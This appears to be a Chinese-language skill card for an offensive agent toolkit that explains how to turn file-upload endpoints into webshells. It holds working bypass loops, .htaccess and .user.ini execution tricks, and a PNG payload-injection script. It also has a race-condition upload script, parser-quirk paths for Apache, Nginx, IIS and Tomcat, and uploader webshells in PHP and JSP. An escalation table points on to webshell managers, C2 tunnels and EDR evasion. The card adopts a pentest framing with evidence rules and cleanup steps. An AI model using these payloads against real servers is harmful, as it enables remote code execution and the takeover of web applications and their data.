---
name: upload-getshell
aliases: ["传上去不知道落哪", "头像上传能不能传马", "附件传php能不能跑", "上传点怎么拿到shell", "抓包里看到filename了"]
description: >-
  有上传点时用：头像 / 附件 / 导入 Excel / 模板 / 富文本图片 / 批量导入 zip。触发：抓包里出现
  `multipart/form-data` 与 `filename=`、前端 accept 限后缀、上传后被重命名或回 `/uploads/<hash>.jpg`、
  上传成功但不知道落哪、不知道能不能执行。产出：一个**能执行**的落地路径（URL + 触发方式 + 解析依据），
  或一个"明确不可执行"的结论（附下载头 / 重渲染 / 403 证据）。
  补充触发词：php 马、一句话、传个马、<?php、webshell 落地。
tags: [upload-getshell, 上传, php马, webshell]
group: file
chain_stage: ② 互联网资产权限·上传落地
absorbed:
  - file-upload-testing / webshell-evasion
  - upload-to-execution-lastmile / php-upload-shell-lastmile / upload-rce-layer-triage
version: 1.0.0
---
# 上传点到 GetShell（后缀 / MIME / 魔数 / 解析差异）
## 一、触发信号
- 抓包出现 `multipart/form-data`、`filename="xxx.jpg"`；前端 `accept="image/*"` 但接口不限。
- 上传回 JSON 带 `url`/`path`/`src`（`/uploads/2026/05/9f3c.jpg`），或只回 `{"code":0}` 不给路径。
- 图片域名是 `img.`/`static.`/`cdn.`/`oss.` 开头——先判是不是对象存储直出（是则转 `object-storage-unauth`）。
- 上传后文件被**重编码**：尺寸变小、`Content-Length` 与原图不一致、`exiftool` 见注释被清空。
- 有导入功能（`.xlsx`/`.csv`/`.zip`）、模板下载再回传、编辑器图片接口；或报错透出落地目录 `move_uploaded_file(): Unable to move ... /www/wwwroot/x/uploads/`。

## 二、判据
| 级别 | 门槛 | 记什么 |
|---|---|---|
| `upload-confirmed` | 请求落地 URL 得到的**不是原文件内容而是命令输出**：`?0=echo%20TGS` 回 `TGS`、`?0=id` 回 `uid=`；JSP 马对 `POST pass=<key>` 回加密体而非 403/原文件字节 | 落地 URL + 后缀 + 解析依据 + 首次 200 原始请求 |
| `upload-unverified` | 文件确实落盘（回读比特一致），但请求得 403 / `Content-Disposition: attachment` / 被重渲染（`image/png`+尺寸变化+注释被清） | 只记"能存不能执行"，附禁止执行的那条响应头 |
| `upload-hint` | 响应码或文案随后缀/内容变化（`.php`→415「非法类型」、`.jpg`→200），或缺 `X-Content-Type-Options`、回显落地目录；无回读 | 记变化前后两行对比 |
| `false-positive` | 落到对象存储且该域名永不执行脚本；路径被 `Content-Disposition` 强下载；`.htaccess` 传上了但目录 `AllowOverride None`（无解析变化） | 写清"为什么不可能执行"，不挂在"高危上传"下 |
硬门槛：`upload-confirmed` 必须附**请求该 URL 拿到我方命令输出**的原始请求 + 响应；只有"上传成功"一律按 `upload-hint` 记。

## 三、命令
### 3.1 摸落地面 + 三轴矩阵（后缀 / MIME / 魔数）
| 轴 | 取值 | 说明 |
|---|---|---|
| 后缀 PHP | `.php .php3 .php4 .php5 .php7 .phtml .pht .phar .phps .inc` | 黑名单常漏 `phtml/phar/php7` |
| 后缀 JSP | `.jsp .jspx .jspf .jsw .jsv .jhtml` | 见 `Server: Apache-Coyote` 先打这组 |
| 后缀 ASP.NET | `.asp .aspx .asa .asax .ascx .ashx .asmx .cer .config` | `.ashx/.asmx` 常不在黑名单 |
| MIME | `image/jpeg` `image/png` `image/gif` `text/plain` `application/octet-stream` `application/x-php` | 只信 Content-Type 的目标占多数 |
| 魔数 | `\xff\xd8\xff\xe0..JFIF` / `\x89PNG\r\n\x1a\n` / `GIF89a` / `PK\x03\x04` | 判前缀的过滤看这个 |
| 其它后缀 | `.svg`(XSS) `.html`(存储 XSS) `.zip/.xlsx`(解压链) | 不执行，但能拿存储型/解压分 |
```bash
echo 'TGSEC-<MARKER>' > p.jpg
curl -sk -i -X POST "<TARGET>/api/upload" -H 'Cookie: <SESSION>' \
  -F "file=@p.jpg;type=image/jpeg;filename=p.jpg" | tee up.log
grep -aiE 'url|path|src|/upload|x-amz|x-oss|bucket' up.log
curl -sk "<落地面URL>" | md5sum; md5sum p.jpg        # 一致 = 原图原样保存，没被渲染
B="<TARGET>/api/upload"; C="Cookie: <SESSION>"
for combo in "a.php|image/jpeg" "a.phtml|image/jpeg" "a.php7|image/png" "a.jpg|application/x-php" \
             "a.php.jpg|image/jpeg" "a.jsp|image/jpeg" "a.jspx|application/octet-stream" "a.ashx|image/png"; do
  fn="${combo%%|*}"; ct="${combo##*|}"
  printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00' > "$fn"
  printf '<?php echo "TGS".(7*7);?>' >> "$fn"
  code=$(curl -sk -o /tmp/r -w '%{http_code}' -X POST "$B" -H "$C" -F "file=@$fn;type=$ct;filename=$fn")
  echo "[$code] $fn <- $ct :: $(head -c 100 /tmp/r)"
done
printf 'GIF89a' > s.gif; printf '<?php echo "TGS".(7*7);?>' >> s.gif   # 只查前 6 字节的目标
```
### 3.2 配置型落地：`.htaccess` 与 `.user.ini`
```bash
printf '<IfModule mod_php7.c>\n  AddType application/x-httpd-php .jpg .abc\n</IfModule>\n<IfModule mod_php.c>\n  AddType application/x-httpd-php .jpg .abc\n</IfModule>\nRequire all granted\n' > .htaccess
curl -sk -X POST "$B" -H "$C" -F "file=@.htaccess;filename=.htaccess"
curl -sk -X POST "$B" -H "$C" -F "file=@s.gif;filename=s.jpg"
curl -sk "<TARGET>/uploads/s.jpg" | head -c 120        # 判据：回 TGS49，不是 GIF89a 二进制
printf 'auto_prepend_file=/var/www/html/uploads/s.gif\n' > .user.ini
curl -sk -X POST "$B" -H "$C" -F "file=@.user.ini;filename=.user.ini"
sleep 1; curl -sk "<TARGET>/uploads/index.php" | head -c 120
```
`.htaccess`：`Require all granted` 是 Apache 2.4 必需（缺了 403，最常见的"不生效"原因）；`AllowOverride None` 时整条链不成立，该目录任意文件都 500/403。
`.user.ini`：只对 FPM/FastCGI 生效（mod_php 无效）；需 `user_ini.filename` 未关；有 `user_ini.cache_ttl`（默认 300 秒）延迟，等新 worker 或最多 5 分钟；作用于该目录及子目录。

### 3.3 二次渲染：先判引擎，再决定还打不打
```bash
curl -sk -o rendered.jpg "<落地面URL>"
exiftool rendered.jpg | grep -aiE 'comment|software'    # 注释/软件标记是否保留
identify -verbose rendered.jpg 2>/dev/null | grep -aiE 'comment|software'
md5sum rendered.jpg p.jpg                               # 一致 = 没渲染，别浪费时间
exiftool -Comment='<?php echo "TGS".(7*7);?>' img.jpg -o img_c.jpg          # ImageMagick 系：注释存活
exiftool -PNG:Description='<?php echo "TGS".(7*7);?>' img.png -o img_c.png
```
- **注释被清空（PHP-GD `imagecreatefrom*`+`imagepng`）= 真二次渲染**，像素以外全丢（注释段注入无效），只能走三条实路：
  1. `.htaccess`/`.user.ini` 让图片后缀被解析（§3.2）；
  2. 目标常**原图存一份、缩略图单独渲染**：直接打未渲染的原图路径（`GIF89a` 多语法追在 GIF 尾）；
  3. 图片马 → `lfi-rfi-deep` 做包含执行（include 时整份文件按 PHP 解析，像素里的 `<?php` 会执行）。

必须让明文进 PNG 的 IDAT（服务端保存原文件、或之后会包含它）时，用 level-0 重压把 payload 放进**未压缩 stored 块**，字节保持明文：
```bash
python3 - <<'PY'
import zlib
d=open('p.png','rb').read(); i=8; idat=b''
while i<len(d):
    n=int.from_bytes(d[i:i+4],'big'); t=d[i+4:i+8]
    if t==b'IDAT': idat+=d[i+8:i+8+n]
    if t==b'IHDR': ihdr=d[i+8:i+8+n]
    i+=12+n
raw=zlib.decompress(idat)+b'<?php echo "TGS".(7*7);?>'   # 尾部追加，解码器按 IHDR 尺寸读完即忽略
c=zlib.compressobj(0); z=c.compress(raw)+c.flush()
ck=lambda t,b: len(b).to_bytes(4,'big')+t+b+(zlib.crc32(t+b)&0xffffffff).to_bytes(4,'big')
open('p_inj.png','wb').write(b'\x89PNG\r\n\x1a\n'+ck(b'IHDR',ihdr)+ck(b'IDAT',z)+ck(b'IEND',b''))
PY
grep -c '<?php' p_inj.png        # 判据：≥1（明文进文件了），且 PIL 仍能打开
```
### 3.4 竞争上传（校验失败即删 / 上传后立即 rename 的窗口）
```bash
python3 - <<'PY'
import threading,requests,urllib3; urllib3.disable_warnings()
T="<TARGET>"; stop=threading.Event(); hits=[]
def up():
    while not stop.is_set():
        try: requests.post(T+"/api/upload", headers={"Cookie":"<SESSION>"}, verify=False, timeout=5,
             files={"file":("r.php",'<?php echo "TGS".(7*7);?>',"image/jpeg")})
        except Exception: pass
def hit():
    while not stop.is_set():
        for p in ("/uploads/r.php","/tmp/r.php","/upload/tmp/r.php"):
            try:
                if "TGS49" in requests.get(T+p,verify=False,timeout=3).text:
                    hits.append(p); stop.set(); print("HIT",p); return
            except Exception: pass
ts=[threading.Thread(target=f) for f in [up]*6+[hit]*6]; [t.start() for t in ts]; [t.join() for t in ts]
print("hits:",hits or "none")
PY
```
窗口通常在「写临时文件之后 → 校验/删除之前」，也可能在「rename 之后、旧名清理之前」；两处都试。

### 3.5 解析差异矩阵（同名文件在不同中间件的命运）
| 中间件 | 文件名 | 成立条件 |
|---|---|---|
| Apache `AddType ... .php` | `x.php.jpg` **不执行**（取最后后缀） | — |
| Apache `AddHandler ... .php` | `x.php.jpg` **执行** | handler 链：`.jpg` 无 handler 继续看 `.php` |
| Apache `AddType ... .php .jpg` | `x.jpg` 执行 | 运维图省事把 jpg 加进去 |
| Nginx+FPM 缺 `fastcgi_split_path_info` | `/up/x.jpg/x.php`、`/up/x.jpg/` | `cgi.fix_pathinfo=1`（默认 1） |
| Nginx+FPM `split_path_info` 正则未锚定 | `/up/x.jpg%0a.php` | 正则结尾没 `$` |
| IIS 6 | `x.asp;.jpg`、`x.asp/1.jpg` | 分号/斜杠截断 |
| IIS 7+ / Tomcat / Windows 通用 | `x.aspx;.jpg`、`x.aspx%20`、`x.jsp::$DATA`、`x.jsp;.jpg`、`x.jsp/.jpg`、`x.php.`（尾点） | handler 映射未禁、NTFS ADS、老版 `;` 路径参数、尾字符剥离 |
### 3.6 上传器型 shell（小体积先落地，再用它自己搬大马）
```php
<?php
$d = isset($_POST['d']) ? $_POST['d'] : __DIR__;
if (!is_dir($d)) @mkdir($d, 0777, true);
foreach ($_FILES as $f) {
  $t = rtrim($d, '/') . '/' . $f['name'];
  echo move_uploaded_file($f['tmp_name'], $t) ? ("OK $t " . filesize($t)) : ("FAIL $t");
  echo "\n";
}
```
一行压缩版（越小越容易过硬大小/内容检查）：`<?php foreach($_FILES as $f){move_uploaded_file($f['tmp_name'],$_POST[d].'/'.$f['name'])&&print(1);}?>`
```bash
curl -sk -X POST "<UPLOADED_URL>" -F "d=/var/www/html/uploads" -F "f=@behinder.php;filename=ki.php"
curl -sk "<TARGET>/uploads/ki.php" -d 'pass=<PASS>' -o /dev/null -w '%{http_code} %{size_download}\n'
curl -sk -X POST "<TARGET>/up/u.jsp?d=/opt/tomcat/webapps/ROOT&n=b.jsp" --data-binary @b.jsp   # JSP 版：原始 body 落盘
```
```jsp
<%@ page import="java.io.*" %><%
FileOutputStream fo=new FileOutputStream(new File(request.getParameter("d"),request.getParameter("n")));
InputStream in=request.getInputStream(); byte[] b=new byte[8192]; int k;
while((k=in.read(b))>0) fo.write(b,0,k); fo.close(); out.print("OK"); %>
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 任意后缀即可执行 | 上传器落地 → 搬冰蝎/哥斯拉马 → 实测能连上 | `webshell-toolkit` → `tunnel-c2` |
| 只能存不能执行，但落地面可被包含 | 图片马 + 包含执行 | `lfi-rfi-deep` |
| 落地面是对象存储 | 判四动词、看桶内产物 | `object-storage-unauth` |
| 能写任意路径但后缀受限 | 直接写站根/服务配置 | `arbitrary-write-to-rce` |
| 只有 `.svg`/`.html` 能落地 | 存储型 XSS、投毒前端资源 | `exfil`、`evidence-index` |
| 上传即被 WAF 拦（200 空 body） | 换马体/加密马/分块传输 | `av-edr-evasion`、`memory-shell-implant` |
## 五、常见假阴性
1. **只试 `.php` 就判死**：目标跑 JSP 时 `.php` 全 415，`.jspx` 却通过。先判语言栈（`Server:`、`X-Powered-By:`、静态资源后缀、错误页样式）再选后缀组。
2. **回下载头就判"不能执行"**：`Content-Disposition: attachment` 只说明这个前端在下载；换直连源站 IP、换上传目录的 nginx 直出路径再打一次。
3. **`.htaccess` 传上但 403 就放弃**：Apache 2.4 缺 `Require all granted` 会 403，补一行就好；`AllowOverride None` 才是真不成立。
4. **二次渲染后 payload 消失就以为上传没用**：注释段被 GD 剥了。改判引擎（§3.3），或打未渲染的原图路径，或转 LFI 包含。
5. **竞争上传打不中 / 图片马能取回但 403**：竞争窗口可能在校验前（临时文件 `/tmp/phpXXXXXX`）而不是删除后，把临时目录也加进循环；403 则是目录里 `php_flag engine off` 或 `open_basedir` 限死，换同级其它可执行目录。

## 六、清理与留痕
- 逐条记：上传接口、后缀/Content-Type/魔数三元组、落地 URL、首次执行成功的原始请求与响应。
- 收工删：上传的马与图片马、`.htaccess`/`.user.ini`、上传器型 shell、竞争上传留下的 `r.php`；不覆盖目标原有文件。搬过的马单独登记（`webshell_add`：冰蝎/哥斯拉 + 明文密钥 + 用户实测能连），否则报告"入口"栏是空的。

## 七、与相邻卡的分工
本卡只管"**从上传点拿到一个能执行的落地路径**"。不含：任意路径写（内容可控写盘）= `arbitrary-write-to-rce`；图片马之后的包含执行 = `lfi-rfi-deep`；桶直连四动词 = `object-storage-unauth`；附件 IDOR = `idor-bola`。落地后的马管理、隧道、持久化分别交 `webshell-toolkit` / `tunnel-c2` / `linux-persistence`。
